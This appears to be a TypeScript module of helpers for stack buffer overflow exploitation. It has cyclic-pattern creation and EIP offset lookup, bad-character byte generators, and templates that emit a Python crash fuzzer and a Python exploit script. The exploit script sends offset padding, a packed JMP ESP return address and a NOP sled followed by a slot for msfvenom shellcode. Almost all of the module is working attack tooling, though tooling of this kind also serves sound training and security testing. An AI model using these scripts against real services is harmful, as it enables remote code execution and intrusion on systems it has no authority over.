const UPPER = "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
const LOWER = "abcdefghijklmnopqrstuvwxyz"
const DIGIT = "0123456789"
export const MAX_PATTERN = UPPER.length * LOWER.length * DIGIT.length * 3 // 20280

export function patternCreate(length: number): string {
  let out = ""
  for (const u of UPPER)
    for (const l of LOWER)
      for (const d of DIGIT) {
        out += `${u}${l}${d}`
        if (out.length >= length) return out.slice(0, length)
      }
  return out
}

// A little-endian EIP hex ("0x41306141" / "41306141") as its four ASCII bytes
function eipToAscii(v: string): string | null {
  const hex = v.trim().replace(/^0x/i, "")
  if (!/^[0-9a-fA-F]{8}$/.test(hex)) return null
  const bytes = [0, 2, 4, 6].map((i) => parseInt(hex.slice(i, i + 2), 16))
  return bytes.reverse().map((b) => String.fromCharCode(b)).join("")
}

// Offset of an EIP value (or a literal substring) in the pattern, or -1
export function patternOffset(input: string, length: number = MAX_PATTERN): number {
  const needle = eipToAscii(input) ?? input.trim()
  return needle ? patternCreate(length).indexOf(needle) : -1
}

export function parseBadChars(text: string): number[] {
  const tokens = text.replace(/0x|\\x/gi, " ").match(/[0-9a-f]{2}/gi) ?? []
  return [...new Set(tokens.map((t) => parseInt(t, 16)))].sort((a, b) => a - b)
}

// Bytes 0x00-0xff minus the excluded set: the string to send for bad-char hunting
export function goodBytes(excluded: number[]): number[] {
  const skip = new Set(excluded)
  const out: number[] = []
  for (let b = 0; b <= 0xff; b++) if (!skip.has(b)) out.push(b)
  return out
}

const hx = (b: number) => `\\x${b.toString(16).padStart(2, "0")}`

export function toPython(bytes: number[]): string {
  return `badchars = b"${bytes.map(hx).join("")}"`
}

export function toCArray(bytes: number[]): string {
  return `unsigned char badchars[] = { ${bytes.map((b) => `0x${b.toString(16).padStart(2, "0")}`).join(", ")} };`
}

export function badCharString(bytes: number[]): string {
  return bytes.map(hx).join("")
}

export function fuzzerScript(target: string, port: string, prefix: string): string {
  return `#!/usr/bin/env python3
import socket, time, sys

target, port = "${target}", ${port || 0}
prefix = "${prefix}"
buf = prefix + "A" * 100

while True:
  try:
    with socket.create_connection((target, port), 5) as s:
      s.recv(1024)
      print(f"fuzzing {len(buf)} bytes")
      s.send(buf.encode() + b"\\r\\n")
      s.recv(1024)
  except Exception:
    print(f"crashed at {len(buf)} bytes")
    sys.exit(0)
  buf += "A" * 100
  time.sleep(1)
`
}

export interface ExploitParams {
  target: string
  port: string
  prefix: string
  offset: number
  retAddr: string
  nops: number
  badChars: string
}

export function exploitScript(p: ExploitParams): string {
  const ret = p.retAddr.trim() || "0xdeadbeef"
  return `#!/usr/bin/env python3
import socket, struct

target, port = "${p.target}", ${p.port || 0}
prefix = b"${p.prefix}"
offset = ${p.offset}
eip = struct.pack("<I", ${ret})       # JMP ESP
nops = b"\\x90" * ${p.nops}

# msfvenom ... -b "${p.badChars}" -f python  -> paste the bytes below
shellcode = b""

buf = prefix + b"A" * offset + eip + nops + shellcode
with socket.create_connection((target, port)) as s:
  s.send(buf + b"\\r\\n")
print("sent", len(buf), "bytes")
`
}
